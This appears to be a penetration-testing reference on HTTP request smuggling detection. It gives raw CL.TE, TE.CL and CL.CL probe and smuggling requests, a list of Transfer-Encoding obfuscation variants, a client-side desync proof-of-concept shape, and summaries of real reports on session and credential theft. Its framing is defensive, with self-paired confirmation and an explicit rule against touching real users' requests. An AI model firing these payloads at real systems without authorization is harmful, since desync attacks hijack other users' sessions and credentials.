# Desync Detection — Deep Reference (CL.TE / TE.CL / TE.TE / CL.CL)

> All requests are HTTP/1.1 with `Connection: keep-alive` unless noted. `\r\n` shown literally where the
> exact bytes matter. **Timing-first, self-paired confirmation only — never capture a real user's request.**

---

## 0. WHY DESYNC EXISTS

A request's length is declared two ways: `Content-Length` (byte count) and `Transfer-Encoding: chunked`
(size-prefixed chunks ended by `0\r\n\r\n`). RFC says if both are present, use TE and strip CL — but
front-end and back-end software often disagree (or parse obfuscated TE differently). When they disagree on
**where request 1 ends**, the leftover bytes are parsed as the **start of request 2** — which belongs to
the next connection user. That prefix is the smuggling primitive.

```
[ FRONT-END ]  thinks request ends HERE -----v
POST / ... CL/TE .... <body>........|GET /smuggled ...
[ BACK-END ]   thinks request ends HERE --^   ^--- back-end treats this as a new request
```

---

## 1. TIMING-DIFFERENTIAL DETECTION (the safe first move)

The trick: craft a probe so that **one** of FE/BE waits for bytes that never arrive → measurable hang. A
valid request returns fast; a desync probe hangs ~read-timeout (often 5–30s). Compare to a baseline.

### CL.TE timing probe (FE=CL, BE=TE)
```
POST / HTTP/1.1
Host: TARGET
Content-Length: 4
Transfer-Encoding: chunked

1
A
X
```
Bytes after blank line: `1\r\nA\r\nX`. FE forwards exactly **4 bytes** (`1\r\nA\r`) per its CL. BE uses TE:
reads chunk-size line `1`, then 1 data byte `A`, then expects the next chunk-size line — **but the stream
stops** → BE blocks → **delay = CL.TE**.

### TE.CL timing probe (FE=TE, BE=CL)
```
POST / HTTP/1.1
Host: TARGET
Content-Length: 6
Transfer-Encoding: chunked

0

X
```
Bytes: `0\r\n\r\nX`. FE chunk-parses: sees terminating `0\r\n\r\n`, request complete, forwards everything.
BE uses CL=6: it has only read `0\r\n\r\n` (5 bytes incl trailing) so it **waits for 1 more byte** → **delay = TE.CL**.

> If neither hangs but both return 200 fast: parsers agree (no classic CL/TE desync) — pivot to obfuscated
> TE (§3), HTTP/2 downgrade (`references/http2-smuggling.md`), or CL.CL (§4).

### Baseline procedure (false-positive killer)
```
1. Send a valid POST / (CL only, real small body) on the same socket → record T_base (e.g. 80ms).
2. Send CL.TE probe → record T_clte.   3. Send TE.CL probe → record T_tecl.
4. Repeat each 3–5×.  A real desync: T_probe - T_base >= ~5s, every time.
   Random ±200ms = jitter, NOT a finding.
```

---

## 2. SAFE SELF-PAIRED CONFIRMATION (prove the primitive)

Confirm by smuggling a **prefix that affects only your own next request**. Use a unique 404 marker path.

### CL.TE confirm (your follow-up gets the smuggled marker)
Request A (the smuggle):
```
POST / HTTP/1.1
Host: TARGET
Content-Length: 52
Transfer-Encoding: chunked

0

GET /smuggle-test-7f3a HTTP/1.1
X-Ignore: x
```
The `0\r\n\r\n` ends the chunked body for the BE; everything after (`GET /smuggle-test-7f3a...`) sits in the
BE's buffer as the start of the *next* request. Immediately send Request B `GET / HTTP/1.1` **on the same
keep-alive connection**. If B's response is the 404 for `/smuggle-test-7f3a` (your marker) → **confirmed**.

> You sent both A and B; you only read your own responses. Do **not** craft this so an unknown next visitor's
> request gets prefixed — that's the unsafe line. In Burp: group A+B in one Repeater tab, "Send in sequence
> over single connection", or use HTTP Request Smuggler's "Confirm" (pairs on one socket automatically).

### TE.CL confirm
Mirror of above: FE chunk-parses, BE length-counts. Use a chunk-size that leaves your marker request line in
the BE buffer. (smuggler.py / Request Smuggler generate the exact byte counts; compute CL = length of the
visible chunked portion only.)

---

## 3. TRANSFER-ENCODING OBFUSCATION (TE.TE — defeats normalization)

When both hops *try* to honor TE but **disagree on which malformed TE counts**, you get TE.TE. Cycle these;
each can make exactly one hop ignore the header. Pair with the §1 timing layout (swap the `Transfer-Encoding`
line for the obfuscated variant).

```
Transfer-Encoding: chunked                 (baseline / control)
Transfer-Encoding : chunked                (SP before colon)
Transfer-Encoding:\tchunked                (HTAB after colon)         [\t = 0x09]
Transfer-Encoding:\x0bchunked              (VTAB before value)        [\v = 0x0b]
Transfer-Encoding:\x0cchunked              (FF before value)          [   0x0c]
Transfer-Encoding\t: chunked               (HTAB before colon)
 Transfer-Encoding: chunked                (leading SP on the line — header folding)
Transfer-Encoding: chunked\r\n             (then a 2nd, bogus:)  Transfer-Encoding: cow
Transfer-Encoding: cow\r\nTransfer-Encoding: chunked   (real one second)
Transfer-Encoding: "chunked"               (quoted value)
Transfer-Encoding: chunkedX                (trailing junk)
Transfer-Encoding:    chunked              (extra SPs)
Transfer-Encoding:\nchunked                (bare LF before value)
X-Foo: bar\r\n Transfer-Encoding: chunked  (obs-fold continuation line)
Transfer-Encoding\r\n : chunked            (CRLF then SP — folded name)
GET / HTTP/1.1\r\nTransfer-Encoding\r\n: chunked   (name split across fold)
```
**Bare-CR / bare-LF tricks**: some parsers treat a lone `\n` as a line end and a lone `\r` as whitespace.
`Foo: bar\rTransfer-Encoding: chunked` (single CR) can hide a TE from one hop. Test `\n` and `\r`
separately as line terminators inside the header block.

---

## 4. CL.CL (duplicate Content-Length)

If two `Content-Length` headers slip through and hops pick different ones:
```
POST / HTTP/1.1
Host: TARGET
Content-Length: 6
Content-Length: 5
Connection: keep-alive

12345G        <-- 6 vs 5 bytes → 1 trailing byte 'G' starts the next request on one hop
```
Most compliant servers reject duplicate CL (400). Where they don't → desync. Also test CL with whitespace/
non-numeric (`Content-Length: 6 `, `Content-Length: +6`, `Content-Length: 0x6`) to get differential parsing.

---

## 5. PAUSE-BASED DESYNC (Apache HTTPD, #1667974 $4,000)

Exploits a back-end **read timeout** instead of header disagreement:
```
1. Open connection, send request headers + partial body.
2. PAUSE (no more bytes) until the FRONT-END's read-timeout fires and it "completes"/forwards the request.
3. After the FE has moved on, send the remaining (smuggled) bytes — they reach the BE attached to the
   next request boundary.
```
Detect: a request that the FE forwards on timeout but the BE keeps reading → response arrives only after the
pause window. Requires tooling that can hold the socket open mid-request (Burp Turbo Intruder / custom socket).

---

## 6. CLIENT-SIDE DESYNC (CSD) — browser is the engine (CVE-2024-21733, #2327341)

No shared server-side back-end needed. The *victim's browser* reuses one connection for multiple requests; if
you can poison that connection, the victim's **own next request** to the origin gets your prefix.

```
Detection target: an endpoint that (a) is reachable over a keep-alive connection the browser will reuse, and
(b) processes/ignores a request body on a method the browser will pool (often a POST that returns a 301/302
or a static response while still reading a body).
```
PoC shape (delivered via attacker page JS using `fetch(..., {mode:'no-cors'})` to prime the pooled socket):
```
POST /endpoint HTTP/1.1
Host: TARGET
Content-Length: <len>

GET /attacker-controlled HTTP/1.1
Foo: x
```
Then the victim's next navigation to TARGET on the pooled connection is prefixed. **Safe PoC**: demonstrate
on your own browser/session only; describe the cross-user weaponization in prose.

---

## 7. DETECTION DECISION TREE

```
front-end present? (Via/X-Cache/cf-ray/Server-change/http2) ── no ──> likely no desync; pivot to CRLF only
        │ yes
        ▼
send CL.TE + TE.CL timing probes (×3, vs baseline)
        │
   delay on CL.TE? ──> confirm CL.TE self-paired (§2) ──> exploit (cache poison / auth bypass)
   delay on TE.CL? ──> confirm TE.CL self-paired
        │ neither
        ▼
cycle TE obfuscation variants (§3)  +  CL.CL (§4)
        │ still nothing
        ▼
HTTP/2 target? ──> H2.CL / H2.TE / h2 CRLF  (references/http2-smuggling.md)
        │
        ▼
try pause-based (§5) and client-side desync (§6) on keep-alive GET/POST endpoints
```

---

## 8. REAL-REPORT CALLOUTS

- **Slack (737140, 864▲)** — CL.TE on slackb.com → prepend to users' requests → **mass ATO** by harvesting
  sessions at scale. The archetypal "desync → session theft" impact.
- **New Relic (498052, 490▲)** — smuggling at login.newrelic.com captured credentials in transit → **password theft**.
- **Zomato (771666, 558▲)** — smuggling on api.zomato to steal **X-Access-Token in bulk**.
- **Apache Tomcat (2299692, CVE-2023-45648)** and **CSD (2327341, CVE-2024-21733)** — server-version-specific;
  fingerprint the back-end (`Server:`/error pages) and match a known CVE before deep probing.
- **Apache HTTPD pause-based (1667974)** — read-timeout desync, $4,000.
